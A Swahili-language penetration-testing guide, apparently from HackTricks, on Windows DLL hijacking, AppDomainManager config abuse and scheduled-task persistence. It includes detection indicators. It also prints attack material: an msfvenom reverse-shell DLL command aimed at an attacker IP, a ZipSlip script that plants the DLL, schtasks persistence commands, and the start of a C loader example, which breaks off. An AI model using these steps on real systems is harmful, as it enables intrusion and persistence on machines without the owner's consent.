# <span class="translation-source-anchor" id="dll-hijacking"></span>Utekaji wa DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

Utekaji wa DLL unahusisha kufanya programu inayoaminika ipakie DLL hasidi. Istilahi hii inajumuisha mbinu kadhaa kama **DLL Spoofing, Injection, na Side-Loading**. Hutumiwa hasa kutekeleza msimbo, kudumisha ufikiaji, na, kwa kiwango kidogo zaidi, kuongeza marupurupu. Ingawa hapa msisitizo ni kuongeza marupurupu, njia ya utekaji hubaki ileile bila kujali lengo.

### <span class="translation-source-anchor" id="common-techniques"></span>Mbinu za Kawaida

Njia kadhaa hutumiwa kuteka DLL, na ufanisi wa kila moja hutegemea mkakati wa programu wa kupakia DLL:<sup>[[4]](#references)</sup>

1. **DLL Replacement**: Kubadilisha DLL halisi na DLL hasidi, kwa hiari ukitumia DLL Proxying ili kuhifadhi utendakazi wa DLL asili.
2. **DLL Search Order Hijacking**: Kuweka DLL hasidi kwenye njia ya utafutaji inayotangulia ile ya DLL halali, kwa kutumia mpangilio wa utafutaji wa programu.
3. **Phantom DLL Hijacking**: Kuunda DLL hasidi ili programu ipakie, ikidhani ni DLL inayohitajika ambayo haipo.
4. **DLL Redirection**: Kubadilisha vigezo vya utafutaji kama `%PATH%` au faili za `.exe.manifest` / `.exe.local` ili kuelekeza programu kwenye DLL hasidi.
5. **WinSxS DLL Replacement**: Kubadilisha DLL halali na DLL hasidi katika saraka ya WinSxS, njia ambayo mara nyingi huhusishwa na DLL side-loading.
6. **Relative Path DLL Hijacking**: Kuweka DLL hasidi kwenye saraka inayodhibitiwa na mtumiaji pamoja na nakala ya programu, kwa namna inayofanana na mbinu za Binary Proxy Execution.

Programu pia inaweza kutekeleza **kipakiaji chake chenyewe cha DLL**. Mchakato wenye marupurupu unaweza kuorodhesha yaliyomo kwenye saraka tanzu kama `Libraries` au `Plugins` na kupitisha DLL iliyochaguliwa kwa programu saidizi, bila kutegemea mpangilio wa kawaida wa Windows wa kutafuta DLL. Ikiwa akaunti nyingine inaweza kuunda faili katika saraka hiyo hiyo, ichukulie kama kidokezo cha kuchunguza: thibitisha utambulisho wa mchakato, ACL inayotumika ya saraka, kanuni ya kuchagua faili, na operesheni ya upakiaji inayoweza kufikiwa. Kuwa na saraka inayoweza kuandikwa kando ya faili tekelezi hakuthibitishi kwamba mchakato hupakia DLL kutoka humo.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Kuongeza import kwenye PE baada ya usakinishaji

Side-loading ya kawaida huacha PE inayoaminika bila kubadilishwa na kufanikiwa kupitia utatuzi wa jina la DLL. **Import grafting**, badala yake, hubadilisha PE ambayo tayari hupakiwa na programu inayoaminika. Mshambuliaji huongeza import descriptor na maingizo yanayohusiana nayo ya lookup/IAT kwa DLL anayodhibiti. Windows inaposhughulikia utegemezi huo kwa kujirudia, hupakia DLL iliyoongezwa kwenye kumbukumbu na kuendesha msimbo wake wa uanzishaji ndani ya mchakato ambao vinginevyo ni halali. Haya ni mabadiliko ya PE iliyohifadhiwa kwenye diski, si operesheni ileile ya kubadilisha pointer ya function ya IAT iliyo hai kwa runtime hook.<sup>[[31]](#references)[[32]](#references)</sup>

PE iliyobadilishwa inaweza kuwa DLL ya kati ya muuzaji badala ya faili tekelezi inayozinduliwa na mtumiaji au Task Scheduler. Mlolongo unaoweza kutumiwa tena ni:<sup>[[32]](#references)</sup>

1. Nakili faili tekelezi halali na vitegemezi vyake kwenye saraka inayodhibitiwa na mshambuliaji.
2. Badilisha miundo ya import ya mojawapo ya vitegemezi ili irekebishe rejea zake zielekee kwenye DLL hasidi, huku ukiendelea kuhifadhi exports zinazotarajiwa na utendaji wa kawaida wa kitegemezi hicho.
3. Sanidi autorun au scheduled task ili ianzishe faili tekelezi halali. Kipakiaji hupakia kitegemezi kilichobadilishwa kwenye kumbukumbu kisha DLL iliyoingizwa upya. Angalia [Kuongeza Marupurupu kwa kutumia Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) kwa uorodheshaji wa task.
4. Weka kazi zinazotumia rasilimali nyingi nje ya `DllMain`; kipakiaji kilichoonekana kiliunda worker thread na kuendeleza usimbuaji wa hatua kwa hatua humo.

Hii ni tofauti na kuvamiwa kwa mnyororo wa ugavi upande wa muuzaji pale kifurushi cha muuzaji kinapokuwa safi na mabadiliko ya import yanapofanyika baada ya usakinishaji. Chunguza kila moduli katika saraka ya faili zilizoandaliwa, si EXE mwenyeji pekee: linganisha orodha za import na hash za vitegemezi na usakinishaji unaojulikana kuwa salama, thibitisha saini, na chunguza binary za muuzaji zinazozinduliwa kutoka maeneo yasiyotarajiwa yanayoweza kuandikwa kama `C:\ProgramData`. Scheduled task inayoelekeza kwenye nakala ya crash reporter au updater katika saraka kama hiyo ni sehemu muhimu hasa ya kuanzia uchunguzi zaidi.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Utekaji wa AppDomainManager (`<exe>.config` + assembly ya mshambuliaji)

DLL sideloading ya kawaida si njia pekee ya kufanya mchakato unaoaminika wa **.NET Framework** upakie msimbo wa mshambuliaji. Ikiwa faili tekelezi inayolengwa ni programu **managed**, CLR pia huangalia **faili ya usanidi wa programu** iliyopewa jina la faili tekelezi hiyo (kwa mfano `Setup.exe.config`). Faili hiyo inaweza kufafanua **AppDomainManager** maalumu. Ikiwa faili ya usanidi inaelekeza kwenye assembly inayodhibitiwa na mshambuliaji iliyowekwa kando ya EXE, CLR huipakia **kabla ya njia ya kawaida ya utekelezaji wa msimbo wa programu** na huiendesha ndani ya mchakato unaoaminika.<sup>[[24]](#references)</sup>

Kwa mujibu wa schema ya usanidi ya .NET Framework ya Microsoft, `<appDomainManagerAssembly>` na `<appDomainManagerType>` zote mbili lazima ziwepo ili manager maalumu itumiwe.<sup>[[16]](#references)[[17]](#references)</sup>

Usanidi wa kiwango cha chini kabisa:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Msimamizi wa kiwango cha chini:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Maelezo ya vitendo:
- Hii ni mbinu **mahususi kwa .NET Framework**. Inategemea uchanganuzi wa faili za usanidi wa CLR, si mpangilio wa Win32 wa kutafuta DLL.
- Programu mwenyeji lazima kwa kweli iwe **EXE inayosimamiwa**. Kwa ukaguzi wa haraka: `sigcheck -m target.exe`, `corflags target.exe`, au angalia **CLR Runtime Header** katika metadata ya PE.
- Jina la faili ya usanidi lazima lilingane kabisa na jina la faili tekelezi (`<binary>.config`) na kwa kawaida huwa **karibu na EXE**.
- Hii ni muhimu kwa **faili tekelezi za Microsoft/wauzaji zilizosainiwa** kwa sababu EXE inayoaminika haibadilishwi, huku assembly hasidi inayosimamiwa ikitekelezwa ndani ya mchakato huo.
- Ikiwa tayari una saraka ya kisakinishi au masasisho inayoruhusu uandishi, utekaji wa AppDomainManager unaweza kutumika kama **hatua ya kwanza**, ukifuatiwa na DLL sideloading ya kawaida au reflective loading kwa hatua za baadaye.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Aina ya AppDomainManager iliyosainiwa kama mbinu inayotumia faili ya usanidi

Utekaji wa kawaida wa usanidi wa AppDomainManager ulioelezwa hapo juu huelekeza kwenye assembly ya mshambuliaji. Njia tofauti ya .NET Framework hutumia **assembly iliyosainiwa**, iliyowekwa karibu na programu mwenyeji au inayoweza kupatikana kwa njia nyingine, ambayo aina yake ya manager husoma data ya faili saidizi inayodhibitiwa na mshambuliaji. Mshambuliaji bado anahitaji udhibiti wa `.exe.config` iliyo karibu na programu mwenyeji inayosimamiwa, pamoja na faili za ziada; saini kwenye assembly iliyochaguliwa haifanyi data yake ya usanidi kuwa salama. Utaratibu huu wa usanidi ni tabia inayojulikana ya AppDomainManager, huku mfuatano wa kutumia aina iliyosainiwa ulioelezwa hapa chini ukionekana katika uchanganuzi wa NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Katika mfuatano huo, usanidi huchagua `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` kutoka `Microsoft.HostIntegration.Connectors`. Wakati wa uanzishaji, hutafuta `fabric.config` katika saraka ya programu. Kipengee cha `customType` hutaja `System.Resources.ResXResourceSet` na kutoa `Resources.resx` kama hoja ya constructor yake, hivyo kufikia kichanganuzi cha rasilimali bila kusambaza DLL ya manager iliyotengenezwa na mshambuliaji. Hili linahitaji assembly iliyosainiwa inayohusiana na AppFabric na madarasa ya framework yaliyotajwa yaweze kupatikana kwenye mfumo lengwa; si sifa ya kila EXE inayosimamiwa.<sup>[[35]](#references)</sup> AppDomainManager iliyosanidiwa pia inahitaji programu yenye uaminifu kamili; vinginevyo CLR hutupa `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Maudhui ya `Resources.resx` ndiyo sehemu inayopokea data kwa ajili ya deserialization, si faili ya data tu; tazama [RESX hadi BinaryFormatter na XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Katika hatua iliyoripotiwa, kipakiaji cha XAML pia kilipata ufunguo wake wa AES kutoka kwenye hash ya SHA-256 ya **mstari mzima wa amri wa programu mwenyeji uliobadilishwa kuwa herufi ndogo** na kilitumia baiti 16 za kwanza za blob iliyosimbuliwa kama IV yake. Kwa hiyo, kuendesha faili hizo tena kwa mstari tofauti wa amri husababisha usimbuaji wa data kushindwa kabla XAML inayofuata haijapakiwa.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager kama kipakuzi + hatua ya kuanzisha scheduled task

Muundo wa uvamizi unaotumika kwa vitendo ni kuambatanisha EXE ya managed inayoaminika na `*.config` hasidi pamoja na DLL hasidi ya AppDomainManager inayofanya kazi kama **bootstrapper ndogo** tu:<sup>[[25]](#references)</sup>

1. Mtumiaji anazindua kisakinishi au kisasishaji cha .NET kilichotiwa saini kutoka eneo linaloonekana kuaminika kama `%USERPROFILE%\Downloads`.
2. Config iliyo kando yake husababisha CLR kupakia assembly ya mshambuliaji **kabla** ya mantiki ya programu halali kuanza.
3. Manager hasidi hufanya **ukaguzi wa njia ya faili** (kwa mfano, huendelea tu ikiwa EXE mwenyeji inaendeshwa kutoka `Downloads`, na huruhusu hatua ya pili iendeshwe kutoka `%LOCALAPPDATA%` pekee).
4. Ukaguzi ukifaulu, hupakua payload halisi kwenye njia ya faili ambayo mtumiaji anaweza kuiandikia, kama `%LOCALAPPDATA%\PerfWatson2.exe`, na husakinisha utaratibu wa kuendelea kuwepo kwa kutumia scheduled task.

Kwa nini lahaja hii ni muhimu:
- EXE mwenyeji iliyotiwa saini hubaki bila kubadilishwa, hivyo uchunguzi wa awali unaokokotoa hash ya faili kuu ya binary pekee unaweza kukosa kugundua uvamizi.
- **Mbinu rahisi ya kukwepa uchanganuzi kwa kutegemea njia ya faili** ni ya kawaida: kuhamisha kundi la ZIP/EXE/DLL hadi Desktop, Temp, au njia ya faili ya sandbox kunaweza kuvunja mnyororo huo kimakusudi.
- DLL ya AppDomainManager ya hatua ya kwanza inaweza kubaki ndogo na isiyovutia sana umakini huku implant halisi ikipakuliwa baadaye.

Mfano mdogo wa utaratibu wa kuendelea kuwepo unaoonekana mara nyingi katika muundo huu:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Maelezo:
- ` /rl highest` humaanisha **kiwango cha juu zaidi kinachopatikana** kwa mtumiaji/kikao hicho; peke yake si njia ya uhakika ya kupata marupurupu ya SYSTEM.
- Mbinu hii mara nyingi huainishwa vizuri zaidi kama **utekelezaji/udumishaji wa ufikiaji kupitia matumizi mabaya ya usanidi wa .NET** kuliko utekaji wa kawaida wa mpangilio wa utafutaji wa DLL inayokosekana, ingawa watekelezaji mara nyingi hutumia mbinu zote mbili kwa mfuatano.

Viashiria vya kuchunguza:
- Faili tekelezi za .NET zilizosainiwa zinazozinduliwa kutoka **njia za faili zilizotolewa kwenye ZIP**, `Downloads`, `%TEMP%`, au folda nyingine zinazoweza kuandikiwa na mtumiaji, zikiwa na `<exe>.config` **iliyowekwa pamoja nazo**.
- Task mpya zilizoratibiwa ambazo kitendo chake kinaelekeza kwenye `%LOCALAPPDATA%`, `%APPDATA%`, au `Downloads` na ambazo majina yake yanafanana na yale ya programu za kusasisha vivinjari au bidhaa za wachuuzi.
- Michakato ya muda mfupi ya bootstrap ya .NET inayopakua EXE nyingine mara moja, kisha kuanzisha `schtasks.exe`.
- Sampuli zinazositisha utekelezaji mapema isipokuwa njia ya faili tekelezi ilingane na saraka inayotarajiwa ndani ya wasifu wa mtumiaji.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Kuteka task iliyopo iliyoratibiwa ili kuanzisha upya mfuatano wa sideload

Kwa udumishaji wa ufikiaji, usitafute tu **uundaji wa task mpya**. Baadhi ya makundi ya wavamizi husubiri hadi programu halali ya usakinishaji iunde **task ya kawaida ya kusasisha** kisha **hubadilisha kitendo cha task** ili jina, mwandishi na kichocheo chake viendelee kuonekana vya kawaida kwa watetezi.

Mtiririko wa kazi unaoweza kutumika tena:
1. Sakinisha/endesha programu halali na utambue task ambayo kwa kawaida huiunda.
2. Hamisha XML ya task na uandike thamani za sasa za `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Badilisha kitendo pekee ili task ianzishe **EXE ya mwenyeji inayoaminika** kutoka saraka ya muda inayoweza kuandikiwa na mtumiaji, ambayo kisha hupakia payload halisi kupitia side-loading au AppDomain.
4. Sajili upya task kwa jina lilelile badala ya kuunda athari mpya ya wazi ya udumishaji wa ufikiaji.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Kwa nini ni vigumu zaidi kugundua:
- Jina la task bado linaweza kuonekana halali (kwa mfano, kisasishaji cha muuzaji wa programu).
- **Huduma ya Task Scheduler** ndiyo inayoianzisha, hivyo ukaguzi wa mchakato mzazi na michakato iliyoutangulia mara nyingi huonyesha mnyororo unaotarajiwa wa uratibu badala ya `explorer.exe`.
- Timu za DFIR zinazotafuta **majina mapya ya task** pekee zinaweza kukosa task ambayo tayari ilikuwa imesajiliwa lakini ambayo kitendo chake sasa kinaelekeza kwenye `%LOCALAPPDATA%`, `%APPDATA%`, au njia nyingine inayodhibitiwa na mshambuliaji.

Vigezo vya haraka vya kuanzia uchunguzi:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Linganisha XML ya `C:\Windows\System32\Tasks\*` na metadata ya `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` na hali ya msingi.
- Toa tahadhari wakati **task ya kisasishaji inayoonekana kuwa ya muuzaji wa programu** inaendesha programu kutoka **saraka ambazo mtumiaji anaweza kuziandikia** au inaanzisha .NET EXE yenye faili ya `*.config` iliyo katika eneo moja nayo.

> [!TIP]
> Kwa mnyororo wa hatua kwa hatua unaoongeza maandalizi ya HTML, usanidi wa AES-CTR, na implants za .NET juu ya DLL sideloading, kagua mtiririko wa kazi ulio hapa chini.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Kufungamanisha hatua iliyopakiwa kwa njia ya side-loading na command line ya huduma

DLL iliyopakiwa kwa njia ya side-loading inaweza kuhitaji zaidi ya host EXE na jina la DLL zinazotarajiwa. Mandiant ilieleza loader inayofungamanisha ufumbuzi wa payload iliyosimbwa kwa njia fiche na hoja ya command line pamoja na jina la executable ya host wake.<sup>[[33]](#references)</sup> Katika mnyororo wa baadaye unaotegemea huduma, host halali iliyonakiliwa ilipakia `mscoree.dll` iliyokuwa karibu nayo, ambayo ilisafirisha `LockClrVersion` na kufumbua hatua iliyopachikwa ndani yake baada tu ya kutengeneza ufunguo wa AES-128 kutokana na hoja ya huduma na jina la msingi la executable ya host. Kila ingizo lilikatwa au kujazwa kwa NUL hadi kufikia baiti 16; ufunguo uliokokotolewa kwa kila baiti ulikuwa `argument XOR embedded_key XOR executable_basename`, kisha payload ilifumbuliwa kwa AES-CBC bila padding. Kubadilisha jina la host au kuiendesha bila hoja inayotarajiwa hubadilisha ufunguo na kuzuia hatua hii kufumbuliwa, hata kama DLL bado inapakiwa. Hifadhi hoja halisi ya command line na jina la msingi unapojaribu kuiga au kuchanganua lahaja hii.<sup>[[34]](#references)</sup>

Hiki ni **kizuizi cha payload kilichoongezwa juu ya DLL side-loading ya kawaida**, si kanuni mpya ya mpangilio wa utafutaji wa DLL wala mbinu inayojitegemea ya kupandisha marupurupu. Muktadha wa usalama wa huduma ndio unaoamua kiwango cha marupurupu kinachopatikana. [Mtiririko wa kazi wa C2 unaotumia GitHub issues na faili za repository](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) unaeleza njia ya baadaye ya kusafirisha data kando.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Kutafuta DLL zinazokosekana

Njia ya kawaida zaidi ya kutafuta DLL zinazokosekana ndani ya mfumo ni kuendesha [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) ya sysinternals, **kwa kuweka** **vichujio 2 vifuatavyo**:

![Mbinu za Kawaida - Kutafuta DLL zinazokosekana: Njia ya kawaida zaidi ya kutafuta DLL zinazokosekana ndani ya mfumo ni kuendesha procmon ya sysinternals, kwa kuweka vichujio 2 vifuatavyo](<../../../images/image (961).png>)

![Mbinu za Kawaida - Kutafuta DLL zinazokosekana: Njia ya kawaida zaidi ya kutafuta DLL zinazokosekana ndani ya mfumo ni kuendesha procmon ya sysinternals, kwa kuweka vichujio 2 vifuatavyo](<../../../images/image (230).png>)

na uonyeshe **File System Activity** pekee:

![Mbinu za Kawaida - Kutafuta DLL zinazokosekana: na uonyeshe File System Activity pekee](<../../../images/image (153).png>)

Ikiwa unatafuta **DLL zinazokosekana kwa ujumla**, **iache** ikiendelea kwa **sekunde** kadhaa.\
Ikiwa unatafuta **DLL inayokosekana ndani ya executable maalumu**, weka kichujio kingine kama **"Process Name" "contains" `<exec name>`**, iendeshe, kisha simamisha kunasa matukio.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Kutumia DLL Zinazokosekana Vibaya

Ili kupandisha marupurupu, tafuta **DLL ambayo mchakato wenye marupurupu unajaribu kuipakia** kutoka eneo unaloweza kuandikia. Hili linaweza kutokea unapodhibiti saraka inayotafutwa kabla ya saraka yenye DLL halali, au wakati DLL inayoombwa haipo na unaweza kuandikia mojawapo ya saraka zinazotafutwa.

### <span class="translation-source-anchor" id="dll-search-order"></span>Mpangilio wa Utafutaji wa DLL

**Ndani ya** [**nyaraka za Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **unaweza kuona jinsi DLL zinavyopakiwa hasa.**

**Programu za Windows** hutafuta DLL kwa kufuata mkusanyiko wa **njia za utafutaji zilizobainishwa mapema**, kwa mpangilio maalumu. Tatizo la DLL hijacking hutokea wakati DLL hatari inawekwa kimkakati katika mojawapo ya saraka hizi, kuhakikisha inapakiwa kabla ya DLL halisi. Suluhisho la kuzuia hili ni kuhakikisha programu inatumia njia kamili inaporejelea DLL inazohitaji.

Unaweza kuona **mpangilio wa utafutaji wa DLL kwenye mifumo ya 32-bit** hapa chini:

1. Saraka ambayo programu ilipakiwa kutoka humo.
2. Saraka ya mfumo. Tumia function ya [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) kupata njia ya saraka hii.(_C:\Windows\System32_)
3. Saraka ya mfumo ya 16-bit. Hakuna function inayopata njia ya saraka hii, lakini saraka hiyo hutafutwa. (_C:\Windows\System_)
4. Saraka ya Windows. Tumia function ya [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) kupata njia ya saraka hii.
   1. (_C:\Windows_)
5. Saraka ya sasa.
6. Saraka zilizoorodheshwa katika environment variable ya PATH. Kumbuka kwamba hii haijumuishi njia ya kila programu inayobainishwa na registry key ya **App Paths**. Key ya **App Paths** haitumiki wakati wa kukokotoa njia ya utafutaji wa DLL.

Huo ndio mpangilio **chaguomsingi** wa utafutaji wakati **SafeDllSearchMode** imewezeshwa. Inapozimwa, saraka ya sasa hupanda hadi nafasi ya pili. Ili kuzima kipengele hiki, unda thamani ya registry ya **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** na uiweke kuwa 0 (kwa chaguomsingi imewezeshwa).

Ikiwa function ya [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) inaitwa pamoja na **LOAD_WITH_ALTERED_SEARCH_PATH**, utafutaji huanzia kwenye saraka ya moduli ya executable ambayo **LoadLibraryEx** inaipakia.

Hatimaye, DLL inaweza kupakiwa kwa njia kamili badala ya kwa jina. Katika hali hiyo, Windows hutafuta DLL yenyewe kwenye njia hiyo pekee; utegemezi unaoombwa kwa jina bado hufuata mpangilio husika wa utafutaji.

Kuna njia nyingine za kubadilisha mpangilio wa utafutaji, lakini sitazieleza hapa.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Kuunganisha uwezo wa kuandika faili yoyote na DLL hijacking inayotumia DLL inayokosekana

**Mbinu inayohusiana:** [kubadilisha mount point kwa kutumia oplock dhidi ya hatua za urekebishaji zenye marupurupu](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Tumia vichujio vya **ProcMon** (`Process Name` = EXE lengwa, `Path` inaishia na `.dll`, `Result` = `NAME NOT FOUND`) kukusanya majina ya DLL ambayo mchakato unajaribu kutafuta lakini hauyapati.<sup>[[14]](#references)</sup>
2. Ikiwa binary inaendeshwa kwa **ratiba/na huduma**, kuweka DLL yenye mojawapo ya majina hayo kwenye **saraka ya programu** (nafasi ya #1 katika mpangilio wa utafutaji) kutasababisha ipakuliwe wakati programu itakapoendeshwa tena. Katika kisa kimoja cha scanner ya .NET, mchakato ulitafuta `hostfxr.dll` katika `C:\samples\app\` kabla ya kupakia nakala halisi kutoka `C:\Program Files\dotnet\fxr\...`.
3. Tengeneza DLL ya payload (kwa mfano, reverse shell) yenye export yoyote: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Ikiwa uwezo ulionao ni wa **kuandika faili yoyote kwa mtindo wa ZipSlip**, tengeneza ZIP ambayo entry yake inatoka nje ya saraka ya uchimbaji ili DLL iwekwe kwenye folda ya programu:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Peleka kumbukumbu iliyobanwa kwenye kisanduku cha kupokea au sehemu ya kushiriki inayofuatiliwa; kazi iliyoratibiwa itakapoanzisha upya mchakato, utapakia DLL hasidi na kutekeleza msimbo wako kwa kutumia akaunti ya huduma.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Kuweka faili kwenye saraka ya DLL side-load kupitia usanidi

**Usanidi wa rasilimali** unaoletwa kutoka mbali, si manifest ya kusasisha faili tekelezi pekee, unaweza kubainisha mahali mteja anapohifadhi faili zilizopakuliwa. Katika matoleo yaliyoathiriwa ya Sogou Input Method ya Windows kabla ya 16.10, `SGTool.exe --appid=scdreg -update` ilileta usanidi wa ikoni za kamusi zenye chapa kupitia HTTP. Jibu lilitumia AES-256-CBC yenye ufunguo na IV zilizopachikwa kwenye `SGTool.exe`, kwa hiyo usimbaji fiche haukuthibitisha seva. Mshambuliaji aliyedhibiti utatuzi wa DNS au jibu la HTTP angeweza kutoa usanidi mbadala uliosimbwa kwa njia fiche. URL zake za upakuaji, thamani zinazolingana za `md5`, na sehemu za `icon` za mahali pa kuhifadhi zingeweza kubadilishwa pamoja; checksum ilithibitisha faili alizochagua mshambuliaji badala ya kuthibitisha kuwa zilitoka kwa msambazaji.<sup>[[36]](#references)</sup>

Fuatilia **sehemu ya usanidi → faili iliyohifadhiwa → kichocheo cha utekelezaji**. Katika hali hii, maingizo bandia ya ikoni yalihifadhi faili tekelezi iliyotiwa sahihi kama `\SogouInput\Components\SogouComMgr.exe` na DLL kama `\SogouInput\Components\libcef.dll`. Usakinishaji au upakiaji wa sehemu uliofuata ulianzisha manager iliyobadilishwa, ambayo ilipakia DLL iliyokuwa kando yake. Vinginevyo, manager halali ingeweza kuanzisha faili tekelezi saidizi iliyokuwa imewekwa kwenye saraka ya `\Components\biz_center\<version_number>\` yenye namba ya toleo wakati wa kushughulikia `-invoke BizCenterComBundle BizCenterCom`; kisha faili hiyo saidizi ilipakia DLL jirani kwa njia ya side-loading. Njia hizi haziwezi kutumika kwa wakati mmoja: ya kwanza inabadilisha manager inayohitajika na ya pili. Zote mbili zinaweza kuvuruga programu, na toleo jipya la sehemu linaweza kupita saraka yenye namba ya toleo ambamo faili ziliwekwa. Utekelezaji hufanyika katika muktadha wa sehemu hiyo, si lazima ukiwa na marupurupu ya juu. Kwa maelezo ya mpaka unaohusiana wa metadata/checksum bila uthibitishaji, angalia [utekaji wa kisasishaji kiotomatiki](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Kulazimisha sideloading kupitia RTL_USER_PROCESS_PARAMETERS.DllPath

Njia ya kina ya kuathiri kwa uhakika njia ya utafutaji ya DLL ya mchakato mpya ni kuweka sehemu ya DllPath katika RTL_USER_PROCESS_PARAMETERS wakati wa kuunda mchakato kwa kutumia API asilia za ntdll. Kwa kuweka hapa saraka inayodhibitiwa na mshambuliaji, mchakato lengwa unaotafuta DLL iliyoagizwa kwa jina (bila njia kamili na bila kutumia alama za upakiaji salama) unaweza kulazimishwa kupakia DLL hasidi kutoka kwenye saraka hiyo.

Wazo kuu
- Unda vigezo vya mchakato kwa RtlCreateProcessParametersEx na utoe DllPath maalum inayoelekeza kwenye folda unayodhibiti (kwa mfano, saraka iliyo na dropper/unpacker yako).
- Unda mchakato kwa RtlCreateUserProcess. Faili binary lengwa inapotafuta DLL kwa jina, loader itatumia DllPath uliyotoa wakati wa kuitafuta, na hivyo kuwezesha sideloading ya kuaminika hata kama DLL hasidi haipo kwenye saraka moja na EXE lengwa.

Vidokezo/vikwazo
- Hii huathiri mchakato mtoto unaoundwa; ni tofauti na SetDllDirectory, ambayo huathiri mchakato wa sasa pekee.
- Lengo lazima liagize au lipakie kwa LoadLibrary DLL kwa jina (bila njia kamili na bila kutumia LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLLs na njia kamili zilizowekwa moja kwa moja kwenye msimbo haziwezi kutekwa. Forwarded exports na SxS zinaweza kubadilisha kipaumbele cha utafutaji.

Mfano mfupi wa C (ntdll, mifuatano ya wide strings, ushughulikiaji wa makosa uliorahisishwa):

<details>
<summary>Mfano kamili wa C: kulazimisha DLL sideloading kupitia RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
